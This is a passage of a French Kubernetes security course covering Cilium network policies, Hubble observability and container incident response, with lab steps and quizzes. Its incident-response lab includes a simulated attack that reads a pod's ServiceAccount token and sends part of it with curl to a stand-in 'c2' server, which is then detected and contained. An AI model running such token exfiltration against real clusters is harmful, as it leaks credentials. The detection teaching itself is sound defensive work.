> Appliquer une politique sans vérifier le label (`kubectl get pods -n lab --show-labels`), puis conclure qu'elle ne marche pas. Autre piège : sélectionner le client en egress DNS et oublier d'autoriser `api`.

## 5.3 L7, DNS et sorties maîtrisées

Une règle L7 fait passer le trafic par un proxy Cilium (Envoy) qui lit la requête et rend un verdict applicatif.

```yaml
spec:
  endpointSelector:
    matchLabels:
      app: api
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: client
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
          rules:
            http:
              - method: GET
                path: "/api/.*"
```

**Lecture pas à pas** : `rules.http` n'autorise que `GET` sur `/api/...` ; le reste reçoit un 403 du proxy et un verdict `DROPPED` dans Hubble. Le port passe par le proxy (surcoût latence/mémoire). Sur 443 sans terminaison, le TLS est illisible : une règle sur le chemin est inopérante ; Cilium voit au mieux le SNI. Ne confondez pas visibilité L7 et contrôle du chiffré.

**DNS et FQDN.** Le proxy DNS intercepte les requêtes vers les serveurs autorisés et filtre les noms via `rules.dns.matchPattern` ; une règle DNS n'autorise jamais TCP, il faut ajouter une règle L3. `toFQDNs` autorise les IP résolues pour un nom, avec un cache suivant les TTL. La politique DNS complète est mise en oeuvre au TP. Pièges : TTL courts ou résolutions multiples donnent des refus transitoires ou des fenêtres trop larges ; `toFQDNs` exige une résolution après application ; autoriser `*.` ou tous les types DNS ouvre un canal d'exfiltration. Pour une contrepartie stable, préférez CIDR documenté ou egress gateway.

> **En production / hedge fund**
> Activez L7 seulement sur les API utiles et journalisez les refus, pas tous les en-têtes. Un flux L7 contient URL, hôtes et parfois jetons : journal sensible. Pour les sorties courtiers, documentez l'IP de sortie (egress gateway), la politique et la preuve Hubble.

## 5.4 Chiffrement et Cluster Mesh

| Critère | WireGuard | IPsec |
|---|---|---|
| Mise en place | Simple, clés gérées par Cilium, interface `cilium_wg0` | XFRM, clés externes possibles selon mode |
| Performance | Bonne, chiffrement léger | Bonne, offload matériel possible |
| Conformité | Valider avec les exigences cryptographiques/FIPS | Souvent attendu en environnement régulé, à valider |
| Dépannage | `cilium status`, état WireGuard | `ip xfrm state`, compteurs |

Les deux chiffrent pod-à-pod entre nœuds, pas à l'intérieur d'un nœud ni à la place de TLS applicatif ; testez MTU et latence. **Cluster Mesh** fédère plusieurs clusters via un k/v store (endpoints, identités, Services globaux). Usages : production/recherche, DR, proximité des données, migration. Pièges : version skew, latence, labels identiques entre environnements, dépendance au k/v store, politiques à écrire dans les deux sens. **mTLS applicatif** : identités de workload (SPIFFE) et mTLS selon édition/version ; vérifiez la disponibilité et ne confondez pas chiffrement de lien et authentification mutuelle.

## 5.5 Hubble : voir, prouver, exporter

```bash
cilium hubble port-forward &
hubble status
hubble observe --namespace lab --last 20
hubble observe --namespace lab --verdict DROPPED --last 50
hubble observe --namespace lab --protocol DNS --last 30
hubble observe --namespace lab --type l7 --last 30
hubble observe --namespace lab -o json --last 5 | jq .
```

**Lecture pas à pas** : `port-forward` expose le relay (4245 par défaut) ; sans relay, chaque agent n'expose que son nœud. `hubble status` vérifie relay et pairs : un flux vide peut venir d'une déconnexion. `--verdict DROPPED` est la preuve négative ; `--protocol DNS` et `--type l7` n'affichent du détail que si la visibilité est active. `--follow` sert au test en direct ; `-o json` s'exporte vers un SIEM. Normalisez les champs à l'ingestion, ils évoluent entre versions.

Exportez métriques (flux, paquets TCP, DNS/HTTP, drops) et flux utiles : échantillonnez le volume, conservez plus longtemps drops et segments sensibles, restreignez l'accès aux métadonnées L7. Buffer fini : surveillez les pertes ; Hubble n'est pas une archive.

## 5.6 Limites et pièges

- **Lock-in CNI** : changer de CNI en production est un projet ; documentez datapath, options et version cible.
- **Policy sans effet** : label absent, mauvais namespace, clé `k8s:` mal écrite ou audit encore actif ; vérifiez avec `cilium endpoint get` et Hubble.
- **DNS et coût** : proxy DNS et CoreDNS sont critiques ; L7 ajoute latence/mémoire, le chiffrement CPU et réduit le MTU ; mesurez p50/p99.
- **L7 partiel et mesh** : TLS non terminé invisible, DNS ne bloque pas l'accès par IP ; testez coupure inter-cluster, version skew et rollback.

> **À savoir expliquer**
> Pourquoi une politique qui sélectionne un endpoint en ingress refuse le reste ; pourquoi l'identité est préférable à l'IP ; comment DNS proxy et cache FQDN suivent les TTL ; pourquoi Hubble ne voit ni fichiers ni processus ; et pourquoi chiffrement de transport et mTLS applicatif sont distincts.

## 5.7 TP 5 — Cilium sur kind : L3/L4, L7/DNS, refus prouvé, chiffrement

**Objectif** : Cilium et Hubble sur kind (2 nœuds), politiques L3/L4 puis L7/DNS, preuves positives/négatives Hubble, option WireGuard, nettoyage.

**Prérequis** : `kind`, `kubectl`, `helm`, CLI `cilium`, `jq`, Docker/Podman, 8 Go de RAM, images `nginx:alpine` et `nicolaka/netshoot`.

### Étape 1 — Cluster sans CNI par défaut et installation

```bash
cat > /tmp/lab-cilium-kind.yaml <<'YAML'
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
networking:
  disableDefaultCNI: true
  kubeProxyMode: "none"
  podSubnet: "10.244.0.0/16"
nodes:
  - role: control-plane
  - role: worker
YAML
kind create cluster --name lab-cilium --config /tmp/lab-cilium-kind.yaml
helm repo add cilium https://helm.cilium.io/ && helm repo update
helm install cilium cilium/cilium -n kube-system \
  --set kubeProxyReplacement=true \
  --set k8sServiceHost=lab-cilium-control-plane \
  --set k8sServicePort=6443 \
  --set ipam.mode=kubernetes \
  --set hubble.enabled=true \
  --set hubble.relay.enabled=true
cilium status --wait
```

- `disableDefaultCNI` et `kubeProxyMode: none` évitent deux datapaths concurrents ; `k8sServiceHost` permet aux pods de joindre l'API sans kube-proxy (si le nom ne résout pas, utilisez l'IP du conteneur control-plane via `docker inspect`).
- Attendu : `Cilium: OK`, `Operator: OK`, `Hubble: OK`. En `CrashLoopBackOff`, lisez `kubectl -n kube-system logs ds/cilium -c cilium-agent --tail=100`.

### Étape 2 — Déployer client, API et vérifier le trafic initial

```bash
kubectl create namespace lab
kubectl -n lab run api --image=nginx:alpine --labels app=api --port=80
kubectl -n lab expose pod api --name=api --port=80 --target-port=80
kubectl -n lab run client --image=nicolaka/netshoot --labels app=client -- sleep 3600
kubectl -n lab wait --for=condition=Ready pod/api pod/client --timeout=120s
kubectl -n lab exec client -- curl -s -o /dev/null -w 'avant=%{http_code}\n' http://api/
```

- Attendu : `avant=200`. Si `curl` échoue, vérifiez `cilium status`, les endpoints et l'IPAM avant d'accuser la politique.

### Étape 3 — L3/L4 : autoriser le client, refuser l'intrus et le prouver

```bash
kubectl -n lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: api-allow-client
spec:
  endpointSelector:
    matchLabels:
      app: api
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: client
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
YAML
kubectl -n lab exec client -- curl -s -o /dev/null -w 'client=%{http_code}\n' http://api/
kubectl -n lab run intruder --image=nicolaka/netshoot --labels app=intruder -- sleep 3600
kubectl -n lab wait --for=condition=Ready pod/intruder --timeout=120s
kubectl -n lab exec intruder -- curl -s -m 5 http://api/ || echo "intrus bloque (code=$?)"
cilium hubble port-forward &
hubble observe --namespace lab --verdict DROPPED --last 20
```

- Attendu : `client=200` ; l'intrus échoue et un flux `DROPPED` `intruder -> api` apparaît dans Hubble (preuve négative). La politique cible l'identité `app=api`, pas le nom du pod.

### Étape 4 — L7 HTTP puis DNS

```bash
kubectl -n lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: api-allow-get-root
spec:
  endpointSelector:
    matchLabels:
      app: api
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: client
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
          rules:
            http:
              - method: GET
                path: "/"
YAML
kubectl -n lab exec client -- curl -s -o /dev/null -w 'GET_root=%{http_code}\n' http://api/
kubectl -n lab exec client -- curl -s -o /dev/null -w 'GET_admin=%{http_code}\n' http://api/admin
kubectl -n lab exec client -- curl -s -o /dev/null -w 'POST_root=%{http_code}\n' -X POST http://api/
hubble observe --namespace lab --type l7 --last 20
```

- Attendu : `GET_root=200`, `GET_admin=403`, `POST_root=403`. Un `404` sur `/admin` (réponse nginx) signifie que la règle L7 n'est pas active. Les politiques L3/L4 et L7 se cumulent.

Ajoutez l'egress DNS filtré puis testez :

```bash
kubectl -n lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: client-egress-dns
spec:
  endpointSelector:
    matchLabels:
      app: client
  egress:
    - toEndpoints:
        - matchLabels:
            "k8s:io.kubernetes.pod.namespace": kube-system
            "k8s-app": kube-dns
      toPorts:
        - ports:
            - port: "53"
              protocol: UDP
          rules:
            dns:
              - matchPattern: "*.lab.svc.cluster.local."
    - toEndpoints:
        - matchLabels:
            app: api
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
YAML
kubectl -n lab exec client -- nslookup api.lab.svc.cluster.local
kubectl -n lab exec client -- nslookup example.com || echo "DNS externe refuse (code=$?)"
kubectl -n lab exec client -- curl -s -o /dev/null -w 'apres_dns=%{http_code}\n' http://api/
hubble observe --namespace lab --protocol DNS --last 20
hubble observe --namespace lab --verdict DROPPED --last 30
```

- Attendu : `api.lab.svc.cluster.local` résout ; `example.com` est refusé ; `apres_dns=200` car la seconde règle autorise l'egress vers `api`. Hubble montre la requête autorisée et le refus. Testez avec un nom jamais résolu avant la politique : un cache masquerait le refus.

### Étape 5 — Option chiffrement WireGuard

```bash
helm upgrade cilium cilium/cilium -n kube-system --reuse-values \
  --set encryption.enabled=true --set encryption.type=wireguard
kubectl -n kube-system rollout status ds/cilium --timeout=180s
cilium status | grep -i -E 'encryption|wireguard|ipsec'
docker exec lab-cilium-worker ip -d link show cilium_wg0
kubectl -n lab exec client -- curl -s -o /dev/null -w 'chiffre=%{http_code}\n' http://api/
```

- Attendu : `Encryption: Wireguard`, interface `cilium_wg0` sur le worker, `chiffre=200`.
- Si WireGuard manque, l'option reste inactive ou l'agent échoue : lisez les logs. Alternative `encryption.type=ipsec` (`ip xfrm state`). Le chiffrement réduit le MTU et ajoute du CPU : testez les deux.

### Étape 6 — Nettoyage et critères de réussite

```bash
kubectl delete namespace lab --ignore-not-found
helm uninstall cilium -n kube-system
kill %1 2>/dev/null || true
kind delete cluster --name lab-cilium
rm -f /tmp/lab-cilium-kind.yaml
```

Critères : Cilium/Hubble prêts sur 2 nœuds ; client autorisé, intrus refusé avec preuve Hubble `DROPPED` ; L7 `GET /` 200, `GET /admin` et `POST /` 403 ; DNS interne autorisé, externe refusé avec preuve Hubble ; WireGuard actif et trafic fonctionnel ; cluster supprimé et port-forward arrêté.

## 5.8 Quiz

1. Pourquoi une politique Cilium qui sélectionne un endpoint en ingress refuse-t-elle le trafic non listé, alors que sans politique tout passe ?
2. Un pod est recréé avec une nouvelle IP mais les mêmes labels. Que devient son identité et pourquoi est-ce utile ?
3. Que voit et que ne voit pas Hubble, et pourquoi ne remplace-t-il pas Tetragon ou Falco ?
4. Quelles conditions permettent à une règle L7 HTTP de lire méthode et chemin, et quel est le piège avec TLS ?
5. Comparez WireGuard et IPsec dans Cilium, avec deux pièges de mise en production.

<details><summary>Réponses</summary>

1. Dès qu'un endpoint est sélectionné dans une direction, Cilium y applique une allow-list : toute règle absente est refusée. Sans politique, l'endpoint n'est pas isolé. L'isolement vient du ciblage ; l'autre direction reste ouverte sauf règle d'egress.
2. L'identité dérive des labels : mêmes labels = même identité, les politiques s'appliquent sans mise à jour de CIDR. Recréations et déplacements ne cassent pas les règles ; un changement de label ou de namespace peut créer une nouvelle identité.
3. Hubble voit les flux du datapath Cilium : identités, IP, ports, protocole, verdicts, DNS et L7 si activé. Il ne voit ni fichiers, ni processus, ni appels système, ni trafic hors datapath. Falco/Tetragon couvrent la détection comportementale et l'enforcement de processus.
4. Il faut dévier le trafic vers le proxy L7 et rendre le contenu lisible (HTTP clair ou TLS terminé). Sur TLS non terminé, le proxy ne voit pas la requête (au mieux le SNI) : une règle méthode/chemin est inopérante. Une règle L7 sur 443 ne contrôle pas l'URL sans terminaison ni mTLS.
5. WireGuard : simple, géré par Cilium, interface dédiée. IPsec : XFRM, clés externes, offload, souvent attendu en conformité. Pièges : baisse du MTU ; FIPS/gestion des clés à valider ; diagnostic différent (`cilium status` vs `ip xfrm state`).

</details>

# Module 6 — Détection, investigation et réponse à incident

## 6.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Modules 3, 4 et 5 lus : Falco, `TracingPolicy`, Cilium, Hubble. TP : `kind`, `helm`, `kubectl`, `cilium`, `jq`, 6 Go de RAM, 1 nœud kind, `netshoot`.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **MITRE ATT&CK** | Base de tactiques et techniques d'attaquants, dont une matrice conteneurs. | Une technique n'est pas une règle : plusieurs signaux ou aucun. |
| **TTP / IoC / IoA** | TTP : mode opératoire. IoC : artefact (hash, IP, nom). IoA : comportement suspect. | IoC se périme vite ; un IoA choisi survit au changement d'outil. |
| **Triage** | Qualification rapide : vrai/faux positif, gravité, périmètre, action. | Confondre « alerte reçue » et « incident confirmé ». |
| **Chaîne de preuve** | Artefacts horodatés, hashés et traçables, du prélèvement à la restitution. | Un journal copié sans source, heure UTC ni hash est contestable. |
| **Confinement** | Isolement réseau, révocation d'identité, gel du workload. | Supprimer le pod détruit la preuve et peut déclencher une recréation. |
| **Kill switch** | Arrêt d'urgence testé (quarantaine, `Sigkill` ciblé, coupure de namespace). | Non testé, c'est une intention ; prévoir le retour arrière. |
| **Runbook** | Procédure versionnée : rôles, étapes, critères de sortie, rollback. | Non rejoué en exercice, il ne résiste pas à 3 h du matin. |
| **Chronologie UTC** | Événements horodatés en UTC avec source et niveau de confiance. | Mélanger heures locales, logs app et alertes sans normalisation. |

**Analogie.** Un incident est une **enquête sur une scène de crime jetable**. Falco voit les gestes dans la pièce (processus, fichiers), Tetragon les badges (hooks noyau), Hubble les portes (réseau). L'enquêteur fige les images avant la disparition du pod, reconstitue la chronologie, puis **ferme les portes sans brûler la pièce**.

**Enjeu hedge fund.** Un incident peut toucher un moteur de marché, une clé courtier ou des données clients. La réponse doit être rapide, graduée et prouvable : pas de suppression prématurée de preuves, pas de coupure de la salle sans décision humaine, pas de rapport sans UTC. DORA/NIS2 exige les traces de détection, décision et confinement.

## 6.1 MITRE ATT&CK pour conteneurs

| Tactique | Techniques typiques | Signaux eBPF / Kubernetes |
|---|---|---|
| Initial access | image piégée, service exposé, exec non autorisé | pod suspect, audit K8s, exec conteneur |
| Execution | shell, script, binaire téléchargé | `execve`, parent inhabituel, arguments |
| Persistence | cron, sidecar, webhook, token | changements de specs, nouveaux workloads |
| Privilege escalation | pod privilégié, `hostPath`, capacités | `matchCapabilities`, montage hôte, `CAP_SYS_ADMIN` |
| Defense evasion | suppression logs, `unshare`, `ptrace`, démontage | accès logs, namespaces, signaux, `mount` |
| Credential access | secrets, `/etc/shadow`, variables d'environnement | lecture de fichiers sensibles, `openat` |
| Discovery | scan réseau, DNS, API | rafales connexions/DNS, `tcp_connect`, Hubble |
| Lateral movement | jeton, Service, pod voisin | nouvelle identité réseau, connexions internes |
| Collection / exfil | copie, envoi HTTP/DNS | volume sortant, destination inconnue |
| Impact | crypto-minage, saturation, destruction | processus gourmand, outil minier, effacement |

Les tactiques se recoupent. Votre matrice indique pour chaque technique **la source qui la couvre, la règle qui alerte, le test négatif et l'angle mort**. Une technique non couverte est une hypothèse de chasse, pas une case cochée.

## 6.2 Scénarios et compositions de détection

- **Shell et reverse shell** : Falco (`Terminal shell in container`) et une politique `execve` Tetragon voient le shell ; le reverse shell ajoute une connexion sortante (Hubble) et souvent `curl`/`nc`. Piège : `kubectl exec` légitime et maintenance déclenchent les mêmes signaux ; corrélez pod, parent, utilisateur, destination.
- **Crypto-minage** : CPU anormal, processus `xmrig` ou binaire non signé, connexion vers un pool, téléchargement. Piège : le binaire peut être renommé ; détectez aussi `/tmp`, le parent shell, le CPU et la destination.
- **Pod privilégié ou évasion** : Pod Security doit refuser les specs privilégiées ; en runtime, `CAP_SYS_ADMIN`, `hostPath`, `nsenter`, montage de `/proc` ou `/` hôte. Piège : une politique limitée à `execve` rate un conteneur qui exploite un binaire existant.
- **Mouvement latéral** : jeton de ServiceAccount utilisé pour lister des secrets ou joindre des Services internes inattendus. Piège : le trafic est légitime en L3/L4 ; il faut identité, audit K8s et ligne de base.
- **Exfiltration** : DNS ou HTTP ; Hubble L7/DNS aide, mais un tunnel chiffré exige métriques de volume et analyse de destination.

> **Erreur de débutant**
> Chercher un « produit » unique qui détecte tout. Falco ne voit pas les verdicts réseau, Hubble ne voit pas les fichiers, Tetragon ne corrèle pas seul l'audit K8s. La valeur vient de la **corrélation** et des tests négatifs.

## 6.3 Corrélation multi-sources

| Source | Force | Limite | Clés utiles |
|---|---|---|---|
| Falco | règles comportementales, fichiers, processus | transport/ring buffer, faux positifs, pas de blocage par défaut | temps, pod, conteneur, processus, cmdline |
| Tetragon | hooks précis, actions noyau, événements structurés | politiques à écrire, coût des hooks, portée | `exec_id`, pod, namespace, parent, fonction |
| Hubble / Cilium | flux, verdicts, DNS, L7 | pas de fichiers/processus, buffer fini | identité, IP, pod, verdict, heure |
| Audit K8s | appels API, exec, changements de specs | volume, activation/exclusion à cadrer | utilisateur, verbe, ressource, namespace |
| Métriques / logs app | contexte métier, requêtes | horloges, format, rétention | timestamp, trace id |

**Clés de jointure** : namespace + pod UID, conteneur, PID hôte, `exec_id` Tetragon, IP à un instant donné et **fenêtre UTC**. IP et noms se recyclent : notez pod UID et heure. Synchronisez les nœuds (NTP/chrony) ; quelques secondes de décalage cassent une corrélation.

```text
06:12:01Z  Falco      lecture token SA (openat)     pod=attacker  proc=cat
06:12:01Z  Tetragon   execve /usr/bin/curl          pod=attacker  parent=sh
06:12:02Z  Hubble     ALLOWED attacker -> c2:80     DNS c2.ir-lab.svc
06:12:05Z  Hubble     DROPPED attacker -> c2:80     policy=quarantine
06:12:05Z  Cilium     confinement appliqué          pod=attacker encore Running
```

Deux capteurs qui voient la même action ne font pas deux faits indépendants. Notez les **événements perdus** (compteurs de drops) : une chronologie incomplète doit le dire.

## 6.4 Preuves, faux positifs et pièges

**Collecter avant de détruire.** Le conteneur est éphémère : supprimer un pod détruit la couche inscriptible et les logs locaux. Ordre de volatilité : mémoire/processus, specs du pod, logs et événements, flux Hubble, audit K8s, images. Pour chaque artefact : source, commande, heure UTC, hash SHA-256, accès restreint. Masquez jetons, mots de passe et données client dans le rapport.

**Faux positifs.** Ils viennent de `kubectl exec` d'exploitation, sauvegardes, sondes et images de debug. Traitez-les par exceptions **étroites** (binaire, namespace, image, parent), jamais par désactivation globale. En cas de désaccord, privilégiez la source la plus proche de l'action (Tetragon pour un exec, Hubble pour un refus) et comparez les horodatages. Mesurez le taux : il détruit la confiance.

## 6.5 Confinement, kill switch, chronologie et runbooks

Le confinement est **gradué** : observez, isolez le réseau, révoquez l'identité, neutralisez le processus, puis coupez le workload ou le nœud.

| Palier | Mise en oeuvre | Preuve | Risque |
|---|---|---|---|
| Observation | `Post` / Falco seul | alertes horodatées | bruit, angle mort |
| Isolation réseau | quarantaine Cilium ciblant le pod | Hubble `DROPPED`, pod `Running` | flux légitimes si sélecteur large |
| Révocation identité | supprimer/rotation du ServiceAccount, jetons | appels API refusés | jetons déjà émis |
| Neutralisation | Tetragon `Sigkill` ciblé après capture | `SIGKILL`, code 137 | tue un processus légitime |
| Coupure workload/nœud | `cordon`, `drain`, arrêt du pod | état du nœud | perte de preuves |
| Kill switch global | politique cluster-wide, arrêt d'un namespace | décision, test rollback | impact trading |

Un kill switch doit être **testé**, limité par label/namespace, avec désactivation immédiate et journal de décision. Ne tuez pas un processus si préserver la preuve et couper le réseau suffit ; ne laissez pas une exfiltration continuer le temps de « tout collecter ». **Chronologie et runbook** : chaque ligne porte heure UTC (NTP), acteur, action, source et fichier de preuve. Le runbook couvre triage, rôles (incident commander, scribe, communication, juridique), collecte, confinement, éradication, restauration, post-mortem. Les seuils de décision sont connus d'avance.

> **En production / hedge fund**
> Un incident de trading se joue en minutes : politique de quarantaine prête, canal hors bande, journal de décisions horodaté. Testez l'isolation d'un pod de marché synthétique. Conservez les preuves hashées à accès restreint et préparez le récit DORA/NIS2 à partir de la chronologie UTC.

> **À savoir expliquer**
> Pourquoi il faut collecter avant de supprimer un pod ; comment corréler Falco, Tetragon et Hubble sans compter deux fois le même fait ; pourquoi un IoC se périme face à un IoA ; et pourquoi un kill switch doit être gradué, testé et réversible.

## 6.6 TP 6 — Chaîne d'attaque simulée, détection croisée, confinement et rapport

**Objectif** : simuler vol de jeton et exfiltration, détecter avec Falco, Tetragon et Hubble, collecter, confiner sans détruire, rapporter en UTC.

**Prérequis** : `kind`, `helm`, `kubectl`, `cilium`, `jq`, Docker/Podman, 6 Go de RAM, 1 nœud kind, images `nicolaka/netshoot` et `nginx:alpine`, noyau ≥ 5.8 avec BTF.

### Étape 1 — Cluster, Cilium/Hubble, Tetragon et Falco

```bash
cat > /tmp/ir-kind.yaml <<'YAML'
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
networking:
  disableDefaultCNI: true
  kubeProxyMode: "none"
  podSubnet: "10.244.0.0/16"
nodes:
  - role: control-plane
YAML
kind create cluster --name lab-ir --config /tmp/ir-kind.yaml
helm repo add cilium https://helm.cilium.io/
helm repo add tetragon https://helm.cilium.io/
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update
helm install cilium cilium/cilium -n kube-system \
  --set kubeProxyReplacement=true --set k8sServiceHost=lab-ir-control-plane \
  --set k8sServicePort=6443 --set ipam.mode=kubernetes \
  --set hubble.enabled=true --set hubble.relay.enabled=true
helm install tetragon tetragon/tetragon -n kube-system
cilium status --wait
kubectl -n kube-system rollout status ds/tetragon --timeout=180s
```

Créez la règle Falco et installez Falco :

```bash
cat > /tmp/ir-falco-values.yaml <<'YAML'
driver:
  kind: modern_ebpf
falco:
  json_output: true
customRules:
  ir-rules.yaml: |-
    - rule: IR Read ServiceAccount Token
      condition: >
        evt.type in (open, openat, openat2) and evt.is_open_read=true
        and fd.name contains "/var/run/secrets/kubernetes.io/serviceaccount/token"
        and container
      output: "IR token read (pod=%k8s.pod.name proc=%proc.name container=%container.name)"
      priority: CRITICAL
YAML
helm install falco falcosecurity/falco -n falco --create-namespace -f /tmp/ir-falco-values.yaml
kubectl -n falco rollout status ds/falco --timeout=180s
```

- Attendu : `cilium status --wait` sain, pods Tetragon et Falco `Running`. `fd.name contains ...` cible le jeton ; `container` exclut l'hôte. Vérifiez le chargement (`grep -i ir-rules` dans les logs Falco) ; les champs dépendent de la version.

### Étape 2 — Cible, attaquant et collecte de référence

```bash
kubectl create namespace ir-lab
kubectl -n ir-lab create sa attacker-sa
kubectl -n ir-lab run c2 --image=nginx:alpine --labels app=c2 --port=80
kubectl -n ir-lab expose pod c2 --name=c2 --port=80 --target-port=80
kubectl -n ir-lab run attacker --image=nicolaka/netshoot --labels app=attacker \
  --overrides='{"spec":{"serviceAccountName":"attacker-sa"}}' --command -- sleep 3600
kubectl -n ir-lab wait --for=condition=Ready pod/attacker pod/c2 --timeout=120s
kubectl -n ir-lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: ir-curl-exec
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Postfix"
              values: ["/curl"]
          matchActions:
            - action: Post
YAML
```

- `c2` est le serveur de collecte (journal nginx) ; `attacker` a un ServiceAccount dédié et un jeton monté. La `TracingPolicyNamespaced` observe `curl` dans `ir-lab` sans bloquer et est en place avant l'attaque. Si `attacker` ne démarre pas, adaptez la commande à l'entrypoint.

### Étape 3 — Simuler la chaîne d'attaque

```bash
kubectl -n ir-lab exec attacker -- sh -c '
  nslookup c2.ir-lab.svc.cluster.local
  TOKEN=$(head -c 24 /var/run/secrets/kubernetes.io/serviceaccount/token)
  curl -s -o /dev/null "http://c2/leak?d=$TOKEN"
  echo exfil_code=$?'
kubectl -n ir-lab logs c2 --tail=5
```

- Attendu : `nslookup` résout `c2`, `exfil_code=0`, nginx logue `GET /leak?d=...`. Étapes : découverte, identifiants, C2, exfiltration. Seuls 24 caractères du jeton sont envoyés : ne le publiez pas, notez « tronqué, hash ».

### Étape 4 — Détection croisée et collecte

Dans des terminaux séparés, ou après les faits en relisant les buffers :

```bash
kubectl -n falco logs ds/falco -c falco --tail=200 | grep 'IR token read'
kubectl -n kube-system logs ds/tetragon -c export-stdout --tail=300 | grep -i 'curl\|attacker'
cilium hubble port-forward &
hubble observe --namespace ir-lab --last 100
```

- Attendu : Falco émet `IR token read` (CRITICAL) ; Tetragon montre `process_kprobe` pour `sys_execve` avec `/usr/bin/curl`, le pod `attacker` et le parent `sh` ; Hubble montre le flux `attacker -> c2:80` en `ALLOWED`.
- Test négatif : `kubectl -n ir-lab exec attacker -- sleep 1` ne produit pas d'événement Tetragon. Notez l'heure UTC de l'attaque et de la lecture.

Collectez les preuves avant toute action :

```bash
mkdir -p /tmp/ir-evidence
date -u +%Y-%m-%dT%H:%M:%SZ > /tmp/ir-evidence/collecte_utc.txt
kubectl -n ir-lab get pod attacker -o yaml > /tmp/ir-evidence/attacker-pod.yaml
kubectl -n ir-lab logs c2 > /tmp/ir-evidence/c2-nginx.log
kubectl -n falco logs ds/falco -c falco > /tmp/ir-evidence/falco.log
kubectl -n kube-system logs ds/tetragon -c export-stdout > /tmp/ir-evidence/tetragon.log
hubble observe --namespace ir-lab -o json --last 200 > /tmp/ir-evidence/hubble.json
sha256sum /tmp/ir-evidence/* > /tmp/ir-evidence/SHA256SUMS
```

- Fichiers horodatés et hashés ; conservez sources et heure de collecte, redigez les jetons dans le rapport.

### Étape 5 — Confiner sans détruire

```bash
kubectl -n ir-lab apply -f - <<'YAML'
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: quarantine-attacker
spec:
  endpointSelector:
    matchLabels:
      app: attacker
  ingress: []
  egress: []
YAML
kubectl -n ir-lab exec attacker -- curl -s -m 3 http://c2/ || echo "egress_bloque=$?"
kubectl -n ir-lab get pod attacker -o wide
hubble observe --namespace ir-lab --verdict DROPPED --last 30
```

- `egress: []` et `ingress: []` activent le deny par défaut ; le pod `attacker` reste `Running`, fichiers et mémoire préservés. Attendu : `curl` échoue, Hubble montre `DROPPED` `attacker -> c2`, **confinement sans destruction**.
- Extension : `kubectl -n ir-lab delete sa attacker-sa` après capture révoque l'identité sans supprimer le pod ; ne supprimez le pod qu'après archivage. Un sélecteur large couperait des flux légitimes : vérifiez la cible et gardez `kubectl delete cnp quarantine-attacker` comme retrait.

### Étape 6 — Rapport, critères de réussite et nettoyage

Rédigez `/tmp/ir-evidence/rapport.md` : résumé, périmètre, chronologie UTC (heure, source, pod, action, preuve), ATT&CK, détections par source, faux positifs, confinement, hashes, angles morts, remédiation. Ajoutez un tableau avec une ligne Falco, une Tetragon (`execve /usr/bin/curl`) et une Hubble (`ALLOWED` puis `DROPPED`), puis :

```bash
date -u +%Y-%m-%dT%H:%M:%SZ >> /tmp/ir-evidence/rapport.md
sha256sum /tmp/ir-evidence/rapport.md >> /tmp/ir-evidence/SHA256SUMS
```

Critères : trois sources installées et corrélées avec pod et heure UTC ; preuves hashées ; confinement appliqué, `curl` refusé, preuve Hubble `DROPPED` ; pod toujours `Running` ; rapport UTC/ATT&CK/remédiation ; aucun jeton en clair.

```bash
kubectl delete namespace ir-lab --ignore-not-found
helm uninstall falco -n falco
helm uninstall tetragon -n kube-system
helm uninstall cilium -n kube-system
hubble observe --help >/dev/null 2>&1 || true
kill %1 2>/dev/null || true
kind delete cluster --name lab-ir
rm -f /tmp/ir-kind.yaml /tmp/ir-falco-values.yaml
```

Archivez rapport et preuves selon la rétention, puis supprimez le cluster. Vérifiez qu'aucun port-forward ne reste et que le namespace `falco` disparaît.

## 6.7 Quiz

1. Pourquoi faut-il collecter les preuves avant de supprimer un pod, et quels artefacts sont les plus volatils ?
2. Comment corréler Falco, Tetragon et Hubble sans compter deux fois le même fait, et quelles clés utilisez-vous ?
3. Quelle différence entre IoC et IoA, et pourquoi privilégier un IoA pour détecter un attaquant qui change d'outil ?
4. Donnez deux pièges d'un kill switch et les contrôles qui les réduisent.
5. Que doit contenir une chronologie d'incident exploitable par un audit ou un régulateur ?

<details><summary>Réponses</summary>

1. Un pod supprimé emporte couche inscriptible, processus et souvent journaux ; une recréation efface l'état. Les plus volatils sont mémoire/processus et état runtime, puis specs, logs, événements, flux Hubble et audit K8s. Chaque prélèvement est horodaté UTC, sourcé, hashé, à accès restreint.
2. En notant la source de chaque fait, le pod UID, le conteneur, le PID/`exec_id` et une fenêtre UTC ; une action vue par deux capteurs est une confirmation, pas deux événements. On synchronise les horloges par NTP et on documente les événements perdus.
3. L'IoC est un artefact (hash, IP, nom) qui change dès que l'attaquant recycle son outil ; l'IoA décrit un comportement (lecture de jeton SA, exec suspect, sortie anormale) qui reste vrai si le binaire est renommé. L'IoA a plus de faux positifs : ligne de base et exceptions étroites.
4. Un kill switch trop large coupe un namespace ou un moteur ; non testé, il échoue ou bloque le rollback ; il peut détruire des preuves. Contrôles : portée label/namespace, double validation ou break-glass journalisé, tests canari, désactivation immédiate, journal de décision.
5. Une suite horodatée UTC avec source, acteur, action, pod/ressource, confiance, fichier de preuve et hash ; la décision et l'heure de chaque confinement ; les événements perdus, écarts horlogers, accès et rétention. Sans source ni UTC, le rapport n'est pas défendable.

</details>

